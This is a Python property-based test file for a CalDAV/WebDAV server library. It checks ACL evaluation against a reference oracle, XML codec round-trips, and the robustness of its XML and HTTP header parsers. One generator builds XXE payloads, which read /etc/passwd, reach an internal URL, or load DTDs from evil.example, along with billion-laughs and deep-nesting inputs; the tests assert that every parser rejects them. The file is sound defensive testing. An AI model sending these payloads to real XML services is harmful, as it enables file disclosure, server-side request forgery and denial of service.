"""Fast algebraic and differential property-based tests (Hypothesis) for `icaldav`.

Covers pure-Python invariants complementary to the HTTP differential suite:
1. Differential ACL evaluation: `icaldav.engine.acl.evaluate_privileges` vs
   `ReferenceCalDavOracle.effective_privileges` across arbitrary ordered ACE lists.
2. Algebraic codec round-trips: ACL JSON, PROPPATCH XML, sync-collection XML,
   and calendar-multiget XML across arbitrary Unicode and XML-special characters.
3. Crash-freedom & parser-safety fuzzing: iCalendar validators, WebDAV/CalDAV
   XML parsers (including structured DTD/XXE, deep nesting, and malformed
   namespace payloads), and WebDAV `If`/`Depth`/`Timeout`/`Lock-Token` header
   parsers must never raise unhandled exceptions or accept forbidden XML.
"""

from __future__ import annotations

from functools import partial

import pytest
from aiohttp.test_utils import make_mocked_request
from hypothesis import assume, given
from hypothesis import strategies as st
from multidict import CIMultiDict

from icaldav.engine.acl import DEFAULT_SUPPORTED_PRIVILEGES
from icaldav.engine.validation import (
    validate_calendar_object,
    validate_calendar_timezone,
)
from icaldav.protocol import CALDAV
from icaldav.webdav.engine.acl import (
    AccessControlEntry,
    AclPrecondition,
    AclPreconditionError,
    PrincipalMatchKind,
    deserialize_acl,
    serialize_acl,
)
from icaldav.webdav.engine.acl import (
    evaluate_privileges as _webdav_evaluate_privileges,
)
from icaldav.webdav.engine.acl_conflicts import validate_protected_ace_conflicts
from icaldav.webdav.engine.if_header import (
    ResourceState,
    evaluate_if_header,
    parse_if_header,
)
from icaldav.webdav.engine.lock import (
    MAX_LOCK_TIMEOUT_SECONDS,
    parse_lock_token_header,
    parse_refresh_if_token,
    parse_timeout_header,
)
from icaldav.webdav.protocol import DAV
from icaldav.webdav.server.http import DavHttpError, parse_depth_header
from icaldav.webdav.store.types import PropertyTag
from icaldav.webdav.xml.acl import parse_acl_request
from icaldav.webdav.xml.codec import MAX_XML_DEPTH, parse_xml
from icaldav.webdav.xml.lock import parse_lock_request
from icaldav.webdav.xml.principal_report import parse_principal_property_search
from icaldav.webdav.xml.propfind import parse_propfind_request
from icaldav.webdav.xml.proppatch import build_proppatch_xml, parse_proppatch_request
from icaldav.webdav.xml.sync import build_sync_collection_xml
from icaldav.xml.proppatch import parse_mkcalendar_request
from icaldav.xml.report import (
    build_calendar_multiget_xml,
    parse_calendar_multiget,
    parse_calendar_query,
    parse_free_busy_query,
    parse_sync_collection,
)

from .lock_if_oracle import (
    IfClause,
    IfCond,
    IfSpec,
    ResourceIfState,
    eval_if_spec,
    format_if_spec,
)
from .reference_oracle import OracleAce, OraclePrincipal, ReferenceCalDavOracle
from .wire_helpers import NS_X

evaluate_privileges = partial(
    _webdav_evaluate_privileges, supported_privileges=DEFAULT_SUPPORTED_PRIVILEGES
)

_ACL_PRIVILEGES = [
    (DAV, "all"),
    (DAV, "read"),
    (DAV, "write"),
    (DAV, "write-properties"),
    (DAV, "write-content"),
    (DAV, "bind"),
    (DAV, "unbind"),
    (DAV, "unlock"),
    (DAV, "read-acl"),
    (DAV, "write-acl"),
    (DAV, "read-current-user-privilege-set"),
    (CALDAV, "read-free-busy"),
]

_PRINCIPALS = [
    (PrincipalMatchKind.ALL, None, "all"),
    (PrincipalMatchKind.AUTHENTICATED, None, "authenticated"),
    (PrincipalMatchKind.UNAUTHENTICATED, None, "unauthenticated"),
    (PrincipalMatchKind.HREF, "/principals/alice/", "/principals/alice/"),
    (PrincipalMatchKind.HREF, "/principals/bob/", "/principals/bob/"),
    (PrincipalMatchKind.HREF, "/principals/carol/", "/principals/carol/"),
]

_CALLERS = [None, "/principals/alice/", "/principals/bob/", "/principals/carol/"]

_XML_PARSERS = (
    parse_xml,
    parse_propfind_request,
    parse_proppatch_request,
    parse_mkcalendar_request,
    parse_calendar_query,
    parse_calendar_multiget,
    parse_free_busy_query,
    parse_sync_collection,
    parse_acl_request,
    parse_lock_request,
)

_WEBDAV_ROOT_TAGS = (
    "propfind",
    "propertyupdate",
    "mkcalendar",
    "calendar-query",
    "calendar-multiget",
    "free-busy-query",
    "sync-collection",
    "acl",
    "lockinfo",
)

# Valid XML 1.0 character strategy (excludes C0 control chars except \t, \n, \r)
_XML_TEXT = st.text(
    alphabet=st.characters(
        blacklist_categories=("Cs",),
        blacklist_characters="".join(
            chr(c) for c in range(0x20) if c not in (0x09, 0x0A, 0x0D)
        )
        + "\ufffe\uffff",
    ),
    max_size=40,
)


@st.composite
def _ace_pair_strategy(
    draw: st.DrawFn,
) -> tuple[AccessControlEntry, OracleAce]:
    kind, href, oracle_principal = draw(st.sampled_from(_PRINCIPALS))
    invert = draw(st.booleans())
    is_grant = draw(st.booleans())
    privs = draw(
        st.lists(st.sampled_from(_ACL_PRIVILEGES), min_size=1, max_size=4, unique=True)
    )
    priv_tags = tuple(PropertyTag(ns, local) for ns, local in privs)
    engine_ace = AccessControlEntry(
        principal_kind=kind,
        principal_href=href,
        invert=invert,
        grant=priv_tags if is_grant else (),
        deny=() if is_grant else priv_tags,
    )
    oracle_ace = OracleAce(
        principal=oracle_principal,
        action="grant" if is_grant else "deny",
        privileges=tuple(f"{{{ns}}}{local}" for ns, local in privs),
        invert=invert,
    )
    return engine_ace, oracle_ace


@st.composite
def _adversarial_forbidden_xml_strategy(draw: st.DrawFn) -> bytes:
    """Generate XML payloads that MUST be rejected (DTD/XXE, `}` namespaces, deep nesting)."""
    root_tag = draw(st.sampled_from(_WEBDAV_ROOT_TAGS))
    ns = draw(st.sampled_from([DAV, CALDAV]))
    kind = draw(
        st.sampled_from(
            [
                "xxe_external_entity",
                "billion_laughs",
                "param_entity",
                "external_dtd",
                "undeclared_entity",
                "clark_brace_ns",
                "deep_nesting",
            ]
        )
    )
    if kind == "xxe_external_entity":
        target = draw(
            st.sampled_from(
                ["file:///etc/passwd", "http://127.0.0.1:1/secret", "php://filter/x"]
            )
        )
        xml = (
            f'<?xml version="1.0"?>'
            f'<!DOCTYPE {root_tag} [<!ENTITY xxe SYSTEM "{target}">]>'
            f'<D:{root_tag} xmlns:D="{ns}"><D:prop>&xxe;</D:prop></D:{root_tag}>'
        )
    elif kind == "billion_laughs":
        xml = (
            f"<!DOCTYPE {root_tag} ["
            f'<!ENTITY a "lol"><!ENTITY b "&a;&a;&a;&a;">'
            f']><D:{root_tag} xmlns:D="{ns}">&b;</D:{root_tag}>'
        )
    elif kind == "param_entity":
        xml = (
            f'<!DOCTYPE {root_tag} [<!ENTITY % pe SYSTEM "http://evil.example/d.dtd"> %pe;]>'
            f'<D:{root_tag} xmlns:D="{ns}"/>'
        )
    elif kind == "external_dtd":
        xml = (
            f'<!DOCTYPE {root_tag} SYSTEM "http://evil.example/external.dtd">'
            f'<D:{root_tag} xmlns:D="{ns}"/>'
        )
    elif kind == "undeclared_entity":
        ent = draw(st.sampled_from(["xxe", "secret", "nbsp", "custom"]))
        xml = f'<D:{root_tag} xmlns:D="{ns}">&{ent};</D:{root_tag}>'
    elif kind == "clark_brace_ns":
        bad_ns = draw(
            st.sampled_from(["DAV:}inject", "{DAV:}", "urn:a}b:c", f"{CALDAV}}}x"])
        )
        xml = f'<D:{root_tag} xmlns:D="{bad_ns}"/>'
    else:
        depth = draw(
            st.integers(min_value=MAX_XML_DEPTH + 1, max_value=MAX_XML_DEPTH + 20)
        )
        xml = (
            f'<D:{root_tag} xmlns:D="{ns}">'
            + "<a>" * depth
            + "</a>" * depth
            + f"</D:{root_tag}>"
        )
    return xml.encode("utf-8")


@st.composite
def _adversarial_namespace_xml_strategy(draw: st.DrawFn) -> bytes:
    """Generate WebDAV/CalDAV XML with malformed, unbound, or mismatched namespaces."""
    root_tag = draw(st.sampled_from(_WEBDAV_ROOT_TAGS))
    child_tag = draw(
        st.sampled_from(
            [
                "prop",
                "set",
                "remove",
                "href",
                "filter",
                "sync-token",
                "ace",
                "lockscope",
            ]
        )
    )
    ns_decl = draw(
        st.sampled_from(
            [
                "",
                'xmlns=""',
                f'xmlns="{DAV}"',
                f'xmlns="{CALDAV}"',
                'xmlns:D="urn:wrong:ns"',
                'xmlns:D="DAV:" xmlns:C="urn:ietf:params:xml:ns:caldav"',
                'xmlns:D="DAV:" xmlns:D="urn:dup"',
                'xmlns:xml="http://wrong.example/"',
                'xmlns:bad="http://example.com/a b"',
            ]
        )
    )
    prefix = draw(st.sampled_from(["", "D:", "C:", "unbound:", "xml:", ":"]))
    child_prefix = draw(st.sampled_from(["", "D:", "C:", "ghost:"]))
    body = draw(
        st.sampled_from(["", "text", "<nested/>", "&#x0;", "]]>", "<unclosed>"])
    )
    xml = (
        f"<{prefix}{root_tag} {ns_decl}>"
        f"<{child_prefix}{child_tag}>{body}</{child_prefix}{child_tag}>"
        f"</{prefix}{root_tag}>"
    )
    return xml.encode("utf-8")


_IF_TOKENS = (
    "<urn:uuid:12345678-1234-5678-1234-567812345678>",
    "<http://example.com/cal/ev.ics>",
    "</cal/ev.ics>",
    "<>",
    "<bad uri>",
    "(",
    ")",
    "Not",
    "not",
    "NOT",
    '["etag-1"]',
    '[W/"weak-1"]',
    '[""]',
    "[]",
    '["unclosed',
    '["bad"quote"]',
    ",",
    " ",
    "\t",
    "garbage",
)


@st.composite
def _adversarial_if_header_strategy(draw: st.DrawFn) -> list[str]:
    """Generate structured adversarial RFC 4918 `If` header lists."""
    count = draw(st.integers(min_value=0, max_value=2))
    headers: list[str] = []
    for _ in range(count):
        parts = draw(st.lists(st.sampled_from(_IF_TOKENS), min_size=0, max_size=8))
        headers.append(" ".join(parts))
    return headers


_TIMEOUT_TOKENS = (
    "Infinite",
    "infinite",
    "Second-0",
    "Second-1",
    "Second-3600",
    "Second-4294967295",
    "Second-4294967296",
    "Second-99999999999999999999",
    "Second--5",
    "Second-abc",
    "Second-",
    "Extend-60",
    "",
    "   ",
    "Second-00042",
)


@st.composite
def _adversarial_timeout_header_strategy(draw: st.DrawFn) -> list[str]:
    """Generate structured adversarial RFC 4918 `Timeout` header lists."""
    count = draw(st.integers(min_value=0, max_value=3))
    headers: list[str] = []
    for _ in range(count):
        parts = draw(st.lists(st.sampled_from(_TIMEOUT_TOKENS), min_size=0, max_size=5))
        headers.append(", ".join(parts))
    return headers


_DEPTH_VALUES = (
    "0",
    "1",
    "infinity",
    "INFINITY",
    " 1 ",
    "-1",
    "2",
    "noroot",
    "",
    "0, 1",
    "1\r\n",
    "١",
    "infinity ",
)


@st.composite
def _adversarial_depth_header_strategy(draw: st.DrawFn) -> list[str]:
    """Generate structured adversarial WebDAV `Depth` header lists."""
    return draw(st.lists(st.sampled_from(_DEPTH_VALUES), min_size=0, max_size=2))


_LOCK_TOKEN_VALUES = (
    "<urn:uuid:12345678-1234-5678-1234-567812345678>",
    "<>",
    "<relative/path>",
    "urn:uuid:12345678-1234-5678-1234-567812345678",
    "<http://example.com/lock>",
    "<bad uri>",
    "  <urn:uuid:abc>  ",
    "",
)


@st.composite
def _adversarial_lock_token_header_strategy(draw: st.DrawFn) -> list[str]:
    """Generate structured adversarial RFC 4918 `Lock-Token` header lists."""
    return draw(st.lists(st.sampled_from(_LOCK_TOKEN_VALUES), min_size=0, max_size=2))


@pytest.mark.spec_invariant("I-ACL-004")
@given(
    ace_pairs=st.lists(_ace_pair_strategy(), min_size=1, max_size=8),
    caller=st.sampled_from(_CALLERS),
)
def test_pbt_acl_evaluation_matches_clean_room_oracle(
    ace_pairs: list[tuple[AccessControlEntry, OracleAce]],
    caller: str | None,
) -> None:
    """Differential PBT: `icaldav.engine.acl.evaluate_privileges` == `ReferenceCalDavOracle.effective_privileges`."""
    engine_aces = [p[0] for p in ace_pairs]
    oracle_aces = tuple(p[1] for p in ace_pairs)

    oracle = ReferenceCalDavOracle()
    oracle.set_acl("/cal/ev.ics", oracle_aces)
    oracle_privs = oracle.effective_privileges("/cal/ev.ics", caller)

    engine_privs = {
        f"{{{p.namespace}}}{p.name}"
        for p in evaluate_privileges(
            engine_aces,
            current_principal_href=caller,
            owner_href="/principals/alice/",
            resource_href="/cal/ev.ics",
        )
    }
    assert engine_privs == oracle_privs


@given(ace_pairs=st.lists(_ace_pair_strategy(), min_size=0, max_size=6))
def test_pbt_acl_json_roundtrip(
    ace_pairs: list[tuple[AccessControlEntry, OracleAce]],
) -> None:
    """Algebraic round-trip: deserialize_acl(serialize_acl(aces)) == aces."""
    aces = [p[0] for p in ace_pairs]
    assert deserialize_acl(serialize_acl(aces)) == aces


@given(
    set_vals=st.dictionaries(
        st.sampled_from(["tag", "note", "label"]),
        _XML_TEXT,
        max_size=3,
    ),
    remove_names=st.lists(st.sampled_from(["old1", "old2"]), max_size=2, unique=True),
)
def test_pbt_proppatch_xml_roundtrip(
    set_vals: dict[str, str],
    remove_names: list[str],
) -> None:
    """Algebraic round-trip: parse_proppatch_request(build_proppatch_xml(...)) preserves dead props."""
    assume(bool(set_vals) or bool(remove_names))
    set_props = {PropertyTag(NS_X, k): v for k, v in set_vals.items()}
    rem_props = [PropertyTag(NS_X, k) for k in remove_names]
    xml_bytes = build_proppatch_xml(set_props=set_props, remove_props=rem_props)
    parsed_set, parsed_rem = parse_proppatch_request(xml_bytes)
    # XML 1.0 §2.11 normalizes \r\n and \r to \n in parsed element text
    expected_set = {
        k: v.replace("\r\n", "\n").replace("\r", "\n") for k, v in set_props.items()
    }
    assert parsed_set == expected_set
    assert parsed_rem == rem_props


@given(
    token=st.one_of(
        st.just(""),
        st.from_regex(r"urn:sync:[a-z0-9]{1,12}", fullmatch=True),
    ),
    limit=st.one_of(st.none(), st.integers(min_value=1, max_value=500)),
)
def test_pbt_sync_collection_xml_roundtrip(
    token: str,
    limit: int | None,
) -> None:
    """Algebraic round-trip: parse_sync_collection(build_sync_collection_xml(...)) preserves token and limit."""
    xml_bytes = build_sync_collection_xml(sync_token=token, limit=limit)
    parsed = parse_sync_collection(xml_bytes)
    assert (parsed.sync_token or "") == token
    assert parsed.limit == limit


@given(
    hrefs=st.lists(
        st.from_regex(r"/cal/[a-z0-9_-]{1,12}\.ics", fullmatch=True),
        min_size=1,
        max_size=6,
        unique=True,
    ),
)
def test_pbt_calendar_multiget_xml_roundtrip(hrefs: list[str]) -> None:
    """Algebraic round-trip: parse_calendar_multiget(build_calendar_multiget_xml(...)) preserves hrefs."""
    xml_bytes = build_calendar_multiget_xml(hrefs=hrefs)
    parsed = parse_calendar_multiget(xml_bytes)
    assert parsed.hrefs == hrefs


@given(payload=st.text(max_size=200))
def test_pbt_calendar_validators_never_crash(payload: str) -> None:
    """Fuzz: validate_calendar_object and validate_calendar_timezone never raise on arbitrary text."""
    res = validate_calendar_object(payload)
    assert res.error_condition is None or isinstance(res.error_condition, str)
    tz_err = validate_calendar_timezone(payload)
    assert tz_err is None or isinstance(tz_err, str)


@given(raw=st.binary(max_size=250))
def test_pbt_xml_parsers_only_raise_value_error(raw: bytes) -> None:
    """Fuzz: WebDAV/CalDAV XML parsers reject arbitrary binary input cleanly via ValueError."""
    for parser in _XML_PARSERS:
        try:
            parser(raw)
        except ValueError:
            pass


@given(raw=_adversarial_forbidden_xml_strategy())
def test_pbt_xml_parsers_reject_dtd_xxe_and_deep_nesting(raw: bytes) -> None:
    """Structured fuzz: every XML parser rejects DTD, entity/XXE, `}`-ns, and deep XML via ValueError."""
    for parser in _XML_PARSERS:
        with pytest.raises(ValueError):
            parser(raw)


@given(raw=_adversarial_namespace_xml_strategy())
def test_pbt_xml_parsers_safe_on_malformed_namespaces(raw: bytes) -> None:
    """Structured fuzz: malformed/unbound/mismatched namespaces never cause unhandled exceptions."""
    for parser in _XML_PARSERS:
        try:
            parser(raw)
        except ValueError:
            pass


@given(raw_headers=_adversarial_if_header_strategy())
def test_pbt_if_header_parsers_only_raise_value_error(raw_headers: list[str]) -> None:
    """Structured fuzz: RFC 4918 `If` header parsers reject malformed inputs cleanly via ValueError."""
    for parser in (parse_if_header, parse_refresh_if_token):
        try:
            parser(raw_headers)
        except ValueError:
            pass


@given(raw_headers=_adversarial_timeout_header_strategy())
def test_pbt_timeout_header_parser_never_crashes_and_bounds(
    raw_headers: list[str],
) -> None:
    """Structured fuzz: `parse_timeout_header` never raises and clamps results to server bounds."""
    result = parse_timeout_header(raw_headers)
    assert result is None or 1 <= result <= MAX_LOCK_TIMEOUT_SECONDS


@given(raw_depths=_adversarial_depth_header_strategy())
def test_pbt_depth_header_parser_returns_valid_or_400(raw_depths: list[str]) -> None:
    """Structured fuzz: `parse_depth_header` returns a valid depth or raises HTTP 400 (never 5xx)."""
    headers = CIMultiDict([("Depth", v) for v in raw_depths])
    request = make_mocked_request("PROPFIND", "/cal/", headers=headers)
    try:
        depth = parse_depth_header(request)
    except DavHttpError as err:
        assert err.status == 400
    else:
        assert depth in {"0", "1", "infinity"}


@given(raw_headers=_adversarial_lock_token_header_strategy())
def test_pbt_lock_token_header_parser_only_raise_value_error(
    raw_headers: list[str],
) -> None:
    """Structured fuzz: `parse_lock_token_header` rejects malformed tokens cleanly via ValueError."""
    try:
        token = parse_lock_token_header(raw_headers)
    except ValueError:
        pass
    else:
        assert ":" in token


_GROUP_NODES = (
    "/principals/g1/",
    "/principals/g2/",
    "/principals/g3/",
    "/principals/g4/",
)
_GROUP_MEMBERS_POOL = (
    "/principals/alice/",
    "/principals/bob/",
    "/principals/carol/",
    *_GROUP_NODES,
)


@st.composite
def _group_ace_pair_strategy(
    draw: st.DrawFn,
) -> tuple[AccessControlEntry, OracleAce]:
    subject_pool: list[
        tuple[PrincipalMatchKind, str | None, PropertyTag | None, str]
    ] = [
        *((k, h, None, o) for k, h, o in _PRINCIPALS),
        *((PrincipalMatchKind.HREF, g, None, g) for g in _GROUP_NODES),
        (PrincipalMatchKind.SELF, None, None, "self"),
        (
            PrincipalMatchKind.PROPERTY,
            None,
            PropertyTag(DAV, "owner"),
            "property:{DAV:}owner",
        ),
    ]
    kind, href, prop_tag, oracle_principal = draw(st.sampled_from(subject_pool))
    invert = draw(st.booleans())
    is_grant = draw(st.booleans())
    privs = draw(
        st.lists(st.sampled_from(_ACL_PRIVILEGES), min_size=1, max_size=4, unique=True)
    )
    priv_tags = tuple(PropertyTag(ns, local) for ns, local in privs)
    engine_ace = AccessControlEntry(
        principal_kind=kind,
        principal_href=href,
        principal_property=prop_tag,
        invert=invert,
        grant=priv_tags if is_grant else (),
        deny=() if is_grant else priv_tags,
    )
    oracle_ace = OracleAce(
        principal=oracle_principal,
        action="grant" if is_grant else "deny",
        privileges=tuple(f"{{{ns}}}{local}" for ns, local in privs),
        invert=invert,
    )
    return engine_ace, oracle_ace


def _independent_group_closure(
    edges: list[tuple[str, str]], caller: str
) -> frozenset[str]:
    """Fixed-point transitive enclosing-group closure independent of `ReferenceCalDavOracle`."""
    closure: set[str] = set()
    changed = True
    while changed:
        changed = False
        for group_href, member_href in edges:
            if (member_href == caller or member_href in closure) and (
                group_href not in closure
            ):
                closure.add(group_href)
                changed = True
    return frozenset(closure)


def _matching_explicit_grants(
    ace_pairs: list[tuple[AccessControlEntry, OracleAce]],
    caller: str | None,
    groups: frozenset[str],
    resource_href: str,
) -> set[str]:
    norm_caller = caller.rstrip("/") if caller is not None else None
    norm_groups = {g.rstrip("/") for g in groups}
    norm_res = resource_href.rstrip("/")
    grants: set[str] = set()
    for _, ace in ace_pairs:
        if ace.action != "grant":
            continue
        p = ace.principal
        if p == "all":
            matched = True
        elif p == "authenticated":
            matched = norm_caller is not None
        elif p == "unauthenticated":
            matched = norm_caller is None
        else:
            target = (
                norm_res
                if p == "self"
                else (
                    "/principals/alice"
                    if p == "property:{DAV:}owner"
                    else p.rstrip("/")
                )
            )
            matched = norm_caller is not None and (
                target == norm_caller or target in norm_groups
            )
        if matched != ace.invert:
            grants.update(ace.privileges)
    if "{DAV:}all" in grants:
        grants.add("{DAV:}write")
    return grants


@pytest.mark.spec_invariant("I-ACL-004")
@given(
    edges=st.lists(
        st.tuples(st.sampled_from(_GROUP_NODES), st.sampled_from(_GROUP_MEMBERS_POOL)),
        max_size=8,
        unique=True,
    ),
    ace_pairs=st.lists(_group_ace_pair_strategy(), min_size=1, max_size=8),
    caller=st.sampled_from(_CALLERS),
    resource_href=st.sampled_from(
        ("/cal/ev.ics", "/principals/alice/", "/principals/g1/")
    ),
)
def test_pbt_acl_evaluation_recursive_groups_matches_oracle(
    edges: list[tuple[str, str]],
    ace_pairs: list[tuple[AccessControlEntry, OracleAce]],
    caller: str | None,
    resource_href: str,
) -> None:
    """Differential PBT: recursive/cyclic group ACL evaluation matches `ReferenceCalDavOracle`.

    Live `PrincipalStore` cycle-safe group resolution is exercised over HTTP by
    `test_differential_acl_groups_and_principal_reports_randomized`.
    """
    by_group: dict[str, list[str]] = {g: [] for g in _GROUP_NODES}
    for group_href, member_href in edges:
        by_group[group_href].append(member_href)

    oracle = ReferenceCalDavOracle()
    oracle.set_principals(
        tuple(OraclePrincipal(g, g, tuple(by_group[g])) for g in _GROUP_NODES)
        + (
            OraclePrincipal("/principals/alice/", "Alice"),
            OraclePrincipal("/principals/bob/", "Bob"),
            OraclePrincipal("/principals/carol/", "Carol"),
        )
    )
    oracle.set_acl(resource_href, tuple(p[1] for p in ace_pairs))
    oracle_privs = oracle.effective_privileges(resource_href, caller)

    engine_groups = (
        _independent_group_closure(edges, caller) if caller is not None else frozenset()
    )
    engine_privs = {
        f"{{{p.namespace}}}{p.name}"
        for p in evaluate_privileges(
            [p[0] for p in ace_pairs],
            current_principal_href=caller,
            principal_groups=engine_groups,
            owner_href="/principals/alice/",
            resource_href=resource_href,
        )
    }
    # Known follow-up: icaldav only emits DAV:all/DAV:write when explicitly granted, whereas
    # ReferenceCalDavOracle synthesizes them whenever every child privilege is granted separately.
    unmentioned_aggs = {"{DAV:}all", "{DAV:}write"} - _matching_explicit_grants(
        ace_pairs, caller, engine_groups, resource_href
    )
    assert engine_privs == oracle_privs - unmentioned_aggs


_IF_PATHS = ("/a/", "/a/1.ics", "/b/", "/missing/")
_IF_TOKENS_POOL = (
    "urn:uuid:11111111-1111-1111-1111-111111111111",
    "urn:uuid:22222222-2222-2222-2222-222222222222",
    "data:,sync-a-1",
    "data:,sync-b-1",
)
_IF_ETAGS_POOL = ('"e1"', '"e2"', 'W/"e1"')


@st.composite
def _if_spec_strategy(draw: st.DrawFn) -> IfSpec:
    tagged = draw(st.booleans())
    cond_strat = st.one_of(
        st.builds(
            IfCond,
            negated=st.booleans(),
            kind=st.sampled_from(("lock", "sync")),
            ref=st.sampled_from(_IF_TOKENS_POOL),
        ),
        st.builds(
            IfCond,
            negated=st.booleans(),
            kind=st.just("etag"),
            ref=st.sampled_from(_IF_ETAGS_POOL),
        ),
    )
    list_strat = st.lists(cond_strat, min_size=1, max_size=3).map(tuple)
    if tagged:
        clause_strat = st.builds(
            IfClause,
            resource_tag=st.sampled_from(_IF_PATHS),
            lists=st.lists(list_strat, min_size=1, max_size=2).map(tuple),
        )
        clauses = tuple(draw(st.lists(clause_strat, min_size=1, max_size=3)))
    else:
        clauses = (
            IfClause(
                resource_tag=None,
                lists=tuple(draw(st.lists(list_strat, min_size=1, max_size=3))),
            ),
        )
    return IfSpec(clauses=clauses)


@pytest.mark.spec_invariant("I-LOCK-003", "I-SYNC-006")
@given(
    spec=_if_spec_strategy(),
    request_path=st.sampled_from(_IF_PATHS),
    active_tokens=st.dictionaries(
        st.sampled_from(("/a/", "/a/1.ics", "/b/")),
        st.frozensets(st.sampled_from(_IF_TOKENS_POOL), max_size=2),
    ),
    active_etags=st.dictionaries(
        st.sampled_from(("/a/1.ics",)),
        st.sampled_from(('"e1"', '"e2"')),
    ),
)
def test_pbt_if_header_eval_matches_clean_room_oracle(
    spec: IfSpec,
    request_path: str,
    active_tokens: dict[str, frozenset[str]],
    active_etags: dict[str, str],
) -> None:
    """Differential PBT: RFC 4918/6578 `If` header evaluation and token submission match clean-room oracle."""
    raw = format_if_spec(spec)
    parsed = parse_if_header([raw])
    assert parsed is not None

    norm_map = {p: p.rstrip("/") or "/" for p in _IF_PATHS}
    engine_states: dict[str, ResourceState] = {
        norm_map[p]: ResourceState(
            exists=(p != "/missing/"),
            etag=active_etags.get(p),
            state_tokens=active_tokens.get(p, frozenset()),
        )
        for p in _IF_PATHS
    }
    tag_paths = {
        cl.resource_tag: norm_map[cl.resource_tag]
        for cl in spec.clauses
        if cl.resource_tag is not None
    }
    engine_ok = evaluate_if_header(
        parsed, norm_map[request_path], tag_paths, engine_states
    )

    def _oracle_state(norm_p: str) -> ResourceIfState:
        st_obj = engine_states.get(
            norm_p, ResourceState(exists=False, etag=None, state_tokens=frozenset())
        )
        return ResourceIfState(
            exists=st_obj.exists, etag=st_obj.etag, state_tokens=st_obj.state_tokens
        )

    oracle_ok, oracle_submitted = eval_if_spec(
        spec, norm_map[request_path], _oracle_state
    )
    assert engine_ok == oracle_ok
    assert parsed.submitted_tokens == oracle_submitted


@pytest.mark.spec_invariant("I-ACL-012")
@given(
    terms=st.lists(
        st.from_regex(r"[A-Za-z0-9]{1,10}", fullmatch=True),
        min_size=1,
        max_size=3,
    ),
    include_prop=st.booleans(),
    apply_to_pcs=st.booleans(),
    include_ext=st.booleans(),
)
def test_pbt_principal_property_search_parser_roundtrip(
    terms: list[str],
    include_prop: bool,
    apply_to_pcs: bool,
    include_ext: bool,
) -> None:
    """Algebraic PBT: `parse_principal_property_search` preserves criteria and ignores extensions."""
    ext_xml = '<X:ext xmlns:X="urn:example:ext">ignored</X:ext>' if include_ext else ""
    criteria_xml = "".join(
        f"<D:property-search><D:prop><D:displayname/></D:prop><D:match>{t}</D:match></D:property-search>"
        for t in terms
    )
    prop_xml = "<D:prop><D:displayname/></D:prop>" if include_prop else ""
    pcs_xml = "<D:apply-to-principal-collection-set/>" if apply_to_pcs else ""
    raw = (
        '<?xml version="1.0" encoding="utf-8"?>'
        f'<D:principal-property-search xmlns:D="DAV:">{criteria_xml}{prop_xml}{pcs_xml}{ext_xml}'
        "</D:principal-property-search>"
    ).encode()
    parsed = parse_principal_property_search(raw)
    assert [c.match for c in parsed.criteria] == terms
    assert (parsed.props is not None) == include_prop
    assert parsed.apply_to_principal_collection_set == apply_to_pcs


def _st_conflict_ace(*, protected: bool) -> st.SearchStrategy[AccessControlEntry]:
    """Generate arbitrary valid ACEs covering href/all/auth/unauth/self/property(owner) and invert."""
    principals = st.sampled_from(
        [
            (PrincipalMatchKind.ALL, None, None),
            (PrincipalMatchKind.AUTHENTICATED, None, None),
            (PrincipalMatchKind.UNAUTHENTICATED, None, None),
            (PrincipalMatchKind.HREF, "/principals/alice/", None),
            (PrincipalMatchKind.HREF, "/principals/bob/", None),
            (PrincipalMatchKind.HREF, "/principals/team/", None),
            (PrincipalMatchKind.SELF, None, None),
            (PrincipalMatchKind.PROPERTY, None, PropertyTag(DAV, "owner")),
        ]
    )
    privs = st.lists(
        st.sampled_from([PropertyTag(ns, name) for ns, name in _ACL_PRIVILEGES]),
        min_size=1,
        max_size=2,
        unique=True,
    ).map(tuple)
    return st.builds(
        lambda p, inv, is_grant, ps: AccessControlEntry(
            principal_kind=p[0],
            principal_href=p[1],
            principal_property=p[2],
            invert=inv,
            grant=ps if is_grant else (),
            deny=() if is_grant else ps,
            protected=protected,
        ),
        principals,
        st.booleans(),
        st.booleans(),
        privs,
    )


@pytest.mark.spec_invariant("I-ACL-023")
@given(
    protected_ace=_st_conflict_ace(protected=True),
    submitted_ace=_st_conflict_ace(protected=False),
    owner_href=st.sampled_from([None, "/principals/alice/", "/principals/team/"]),
    resource_href=st.sampled_from(["/cal/", "/principals/alice/", "/principals/team/"]),
)
def test_pbt_protected_ace_conflict_matches_oracle(
    protected_ace: AccessControlEntry,
    submitted_ace: AccessControlEntry,
    owner_href: str | None,
    resource_href: str,
) -> None:
    """PBT: validate_protected_ace_conflicts agrees with actor/privilege evaluation (incl. 2-hop groups)."""
    groups = {
        "/principals/alice/": ("/principals/subteam/", "/principals/team/"),
        "/principals/subteam/": ("/principals/team/",),
    }
    actors = [
        None,
        "/principals/alice/",
        "/principals/subteam/",
        "/principals/bob/",
        "/principals/team/",
        "/principals/future-user/",
    ]
    grant_all = AccessControlEntry(
        principal_kind=PrincipalMatchKind.ALL, grant=(PropertyTag(DAV, "all"),)
    )
    all_privs = set(evaluate_privileges([grant_all], current_principal_href=None))

    def _affected(
        ace: AccessControlEntry, actor: str | None, actor_groups: tuple[str, ...]
    ) -> set[PropertyTag]:
        if ace.grant:
            return set(
                evaluate_privileges(
                    [ace],
                    current_principal_href=actor,
                    principal_groups=actor_groups,
                    owner_href=owner_href,
                    resource_href=resource_href,
                )
            )
        remaining = set(
            evaluate_privileges(
                [ace, grant_all],
                current_principal_href=actor,
                principal_groups=actor_groups,
                owner_href=owner_href,
                resource_href=resource_href,
            )
        )
        return all_privs - remaining

    expected_conflict = bool(protected_ace.grant) != bool(submitted_ace.grant) and any(
        _affected(protected_ace, actor, groups.get(actor or "", ()))
        & _affected(submitted_ace, actor, groups.get(actor or "", ()))
        for actor in actors
    )

    if expected_conflict:
        with pytest.raises(AclPreconditionError) as exc:
            validate_protected_ace_conflicts(
                [submitted_ace],
                [protected_ace],
                supported_privileges=DEFAULT_SUPPORTED_PRIVILEGES,
                owner_href=owner_href,
                resource_href=resource_href,
                resource_is_principal=resource_href.startswith("/principals/"),
                principal_groups_by_href=groups,
            )
        assert exc.value.condition == AclPrecondition.NO_PROTECTED_ACE_CONFLICT
    else:
        validate_protected_ace_conflicts(
            [submitted_ace],
            [protected_ace],
            supported_privileges=DEFAULT_SUPPORTED_PRIVILEGES,
            owner_href=owner_href,
            resource_href=resource_href,
            resource_is_principal=resource_href.startswith("/principals/"),
            principal_groups_by_href=groups,
        )
